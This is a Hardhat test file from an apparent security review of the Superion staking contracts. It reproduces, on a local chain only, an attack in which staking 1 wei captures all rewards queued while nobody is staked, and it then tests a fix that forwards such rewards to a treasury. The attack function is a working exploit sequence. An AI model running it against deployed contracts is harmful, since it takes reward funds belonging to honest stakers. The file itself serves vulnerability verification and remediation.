// KupiaSec claim check (2026-11-29), LOCAL ONLY (chain 31337). Nothing deployed, no public RPC.
// Claim: while nobody is staked, rewards go to queuedRewards; then someone stakes 1 wei, calls depositRewards(1 wei)
// and captures the whole queue.
const {expect}=require('chai');const {ethers}=require('hardhat');const {time}=require('@nomicfoundation/hardhat-network-helpers');const fs=require('fs');
const S=x=>ethers.parseEther(String(x)),F=x=>ethers.formatEther(x),ev={};
async function deploy(name,delay){
 const [admin,attacker,bob,carol,treasury]=await ethers.getSigners();
 const token=await(await ethers.getContractFactory('SuperionToken')).deploy(admin.address);
 const st=await(await ethers.getContractFactory(name)).deploy(await token.getAddress(),admin.address,delay);
 await token.approve(await st.getAddress(),ethers.MaxUint256);
 for(const x of[attacker,bob,carol]){await token.transfer(x.address,S('100000'));await token.connect(x).approve(await st.getAddress(),ethers.MaxUint256);}
 return {admin,attacker,bob,carol,treasury,token,st,delay};
}
// Attack: 1 wei stake, 1 wei deposit, wait the eligibility delay without touching the contract, claim.
async function attack(f){
 const a=f.attacker,b0=await f.token.balanceOf(a.address);
 await f.st.connect(a).stake(1n);await f.st.connect(a).depositRewards(1n);
 // an honest staker joining right after does NOT dilute the attacker (distribution already happened)
 await f.st.connect(f.carol).stake(S('10000'));
 await time.increase(f.delay+1);
 let claimed=0n;try{const x=await f.token.balanceOf(a.address);await f.st.connect(a).claimRewards();claimed=(await f.token.balanceOf(a.address))-x;}catch(e){claimed=0n;}
 await f.st.connect(a).requestUnstake(1n);await time.increase(7*86400+1);await f.st.connect(a).completeUnstake();
 const net=(await f.token.balanceOf(a.address))-b0;
 return {claimed,net,carolEarned:await f.st.earned(f.carol.address)};
}
// Realistic queue: Bob staked, fees came, Bob fully unstaked, then 1000 SUPER of fees arrived with zero supply.
async function queueWithZeroSupply(f){
 await f.st.connect(f.bob).stake(S('5000'));await time.increase(f.delay+1);await f.st.depositRewards(S('50'));
 await f.st.connect(f.bob).claimRewards();await f.st.connect(f.bob).requestUnstake(S('5000'));
 expect(await f.st.totalSupply()).to.equal(0n);
 await f.st.depositRewards(S('1000'));// e.g. marketplace fee share
}

describe('KupiaSec claim: zero-supply queuedRewards captured by a 1 wei staker (LOCAL ONLY)',function(){
 after(()=>{fs.mkdirSync('logs',{recursive:true});fs.writeFileSync('logs/staking-queued-capture-evidence.json',JSON.stringify({warning:'LOCAL ONLY, nothing deployed',...ev},(_,v)=>typeof v==='bigint'?v.toString():v,2)+'\n');});

 for(const [label,name,delay] of [['V2.1 logic (mainnet-like, delay 3600 s)','SuperionStakingV2Before',3600],['V3 staking as deployed on Sepolia (delay 60 s)','SuperionStakingV2PreQueueFix',60]])
 it(`REPRO ${label}: attacker with 1 wei captures the whole 1000 SUPER queue`,async()=>{
  const f=await deploy(name,delay);await queueWithZeroSupply(f);
  expect(await f.st.queuedRewards()).to.equal(S('1000'));
  const r=await attack(f);
  expect(r.claimed).to.equal(S('1000')+1n);          // whole queue + his own 1 wei deposit
  expect(r.net).to.equal(S('1000'));                 // net profit, cost = 2 wei + gas
  expect(r.carolEarned).to.equal(0n);                // honest 10 000 SUPER staker gets nothing of it
  ev[label]={queued:'1000 SUPER',attackerStake:'1 wei',attackerDeposit:'1 wei',attackerClaimedWei:r.claimed,attackerNetWei:r.net,honestCarolEarnedWei:r.carolEarned,delaySeconds:delay};
 });

 it('REPRO V3: queue from a fresh deployment (nobody ever staked) is captured the same way',async()=>{
  const f=await deploy('SuperionStakingV2PreQueueFix',60);await f.st.depositRewards(S('250'));
  const r=await attack(f);expect(r.net).to.equal(S('250'));ev.freshDeployV3={attackerNetWei:r.net};
 });

 it('PRECONDITION: the eligibility delay does not stop it if the attacker stays passive; claiming too early only reverts',async()=>{
  const f=await deploy('SuperionStakingV2PreQueueFix',60);await f.st.depositRewards(S('100'));
  await f.st.connect(f.attacker).stake(1n);await f.st.connect(f.attacker).depositRewards(1n);
  await expect(f.st.connect(f.attacker).claimRewards()).to.be.revertedWithCustomError(f.st,'RewardsNotEligible');
  // the reverted early claim changes nothing (revert rolls back); he just waits the delay and claims everything
  expect(await f.st.queuedRewards()).to.equal(0n);
  await time.increase(61);
  const b=await f.token.balanceOf(f.attacker.address);await f.st.connect(f.attacker).claimRewards();
  expect((await f.token.balanceOf(f.attacker.address))-b).to.equal(S('100')+1n);
 });

 // ---------------- FIX (V2.4 local prototype) ----------------
 async function fixed(){const f=await deploy('SuperionStakingV2',60);await f.st.setQueueRecipient(f.treasury.address);return f;}
 it('FIX: same attack -> attacker gets 0, the 1000 SUPER go to the treasury when they arrive',async()=>{
  const f=await fixed();const t0=await f.token.balanceOf(f.treasury.address);
  await f.st.connect(f.bob).stake(S('5000'));await time.increase(61);await f.st.depositRewards(S('50'));
  await f.st.connect(f.bob).claimRewards();await f.st.connect(f.bob).requestUnstake(S('5000'));
  await expect(f.st.depositRewards(S('1000'))).to.emit(f.st,'QueuedRewardsForwarded').withArgs(f.treasury.address,S('1000'));
  expect(await f.st.queuedRewards()).to.equal(0n);
  const r=await attack(f);
  expect(r.net).to.equal(0n);expect(r.claimed).to.equal(1n);// only his own 1 wei back
  expect((await f.token.balanceOf(f.treasury.address))-t0).to.equal(S('1000'));
  ev.fix={attackerNetWei:r.net,treasuryReceivedWei:(await f.token.balanceOf(f.treasury.address))-t0};
 });
 it('FIX: leftover queue while supply is 0 (dust requeued as the last staker leaves during his delay) is forwarded at the next stake, not given to it',async()=>{
  const f=await fixed();await f.st.connect(f.bob).stake(S('700'));await time.increase(61);
  await f.st.connect(f.carol).stake(S('300'));await f.st.depositRewards(S('15'));
  await f.st.connect(f.bob).claimRewards();await f.st.connect(f.bob).requestUnstake(S('700'));
  await f.st.connect(f.carol).requestUnstake(S('300')); // in her delay: 4.5 requeued, supply now 0
  expect(await f.st.totalSupply()).to.equal(0n);expect(await f.st.queuedRewards()).to.equal(S('4.5'));
  const r=await attack(f);expect(r.net).to.equal(0n);
  expect(await f.token.balanceOf(f.treasury.address)).to.equal(S('4.5'));
 });
 it('FIX: flushQueuedRewards is permissionless, only with zero supply and a recipient; setQueueRecipient is admin-only',async()=>{
  const f=await deploy('SuperionStakingV2',60);
  // C1: cannot park a queue first, so flush-without-recipient is checked on an empty queue
  await expect(f.st.connect(f.attacker).flushQueuedRewards()).to.be.revertedWithCustomError(f.st,'NoQueueRecipient');
  await expect(f.st.connect(f.attacker).setQueueRecipient(f.attacker.address)).to.be.reverted;
  await f.st.setQueueRecipient(f.treasury.address);
  await expect(f.st.depositRewards(S('10'))).to.emit(f.st,'QueuedRewardsForwarded').withArgs(f.treasury.address,S('10'));
  expect(await f.token.balanceOf(f.treasury.address)).to.equal(S('10'));
  await f.st.connect(f.bob).stake(S('1'));await expect(f.st.connect(f.attacker).flushQueuedRewards()).to.be.revertedWithCustomError(f.st,'StakersPresent');
 });
 it('FIX: normal distribution with stakers present is unchanged (pro-rata, backing holds)',async()=>{
  const f=await fixed();await f.st.connect(f.bob).stake(S('700'));await f.st.connect(f.carol).stake(S('300'));await time.increase(61);
  await f.st.depositRewards(S('100'));
  const b=await f.token.balanceOf(f.bob.address),c=await f.token.balanceOf(f.carol.address);
  await f.st.connect(f.bob).claimRewards();await f.st.connect(f.carol).claimRewards();
  expect((await f.token.balanceOf(f.bob.address))-b).to.equal(S('70'));expect((await f.token.balanceOf(f.carol.address))-c).to.equal(S('30'));
  expect(await f.token.balanceOf(await f.st.getAddress())).to.equal(await f.st.totalSupply()+await f.st.totalUnbonding()+await f.st.totalRewardsOwed()+await f.st.queuedRewards());
  expect(await f.token.balanceOf(f.treasury.address)).to.equal(0n);
 });
 it('C1: without a recipient set, depositRewards at zero supply reverts; the 1-wei capture is impossible',async()=>{
  const f=await deploy('SuperionStakingV2',60);
  await expect(f.st.depositRewards(S('1000'))).to.be.revertedWithCustomError(f.st,'QueueRecipientNotSet');
  expect(await f.st.queuedRewards()).to.equal(0n);
  expect(await f.st.totalSupply()).to.equal(0n);
  // attacker can still stake 1 wei (empty queue), but there is nothing parked to capture
  await f.st.connect(f.attacker).stake(1n);await f.st.connect(f.attacker).depositRewards(1n);
  await time.increase(f.delay+1);
  const b=await f.token.balanceOf(f.attacker.address);await f.st.connect(f.attacker).claimRewards();
  expect((await f.token.balanceOf(f.attacker.address))-b).to.equal(1n);
 });
 it('C1: leftover queue after the last staker leaves cannot be staked into (nor captured) until a recipient is set',async()=>{
  const f=await deploy('SuperionStakingV2',60);
  await f.st.connect(f.bob).stake(S('10'));await f.st.depositRewards(S('5'));
  await f.st.connect(f.bob).requestUnstake(S('10')); // in his delay: 5 requeued, supply now 0
  expect(await f.st.totalSupply()).to.equal(0n);expect(await f.st.queuedRewards()).to.equal(S('5'));
  await expect(f.st.connect(f.attacker).stake(1n)).to.be.revertedWithCustomError(f.st,'QueueRecipientNotSet');
  await expect(f.st.depositRewards(1n)).to.be.revertedWithCustomError(f.st,'QueueRecipientNotSet');
  const t0=await f.token.balanceOf(f.treasury.address);
  await f.st.setQueueRecipient(f.treasury.address); // flushes the leftover
  expect((await f.token.balanceOf(f.treasury.address))-t0).to.equal(S('5'));
  expect(await f.st.queuedRewards()).to.equal(0n);
  const r=await attack(f);expect(r.net).to.equal(0n);expect(r.claimed).to.equal(1n);
 });
});
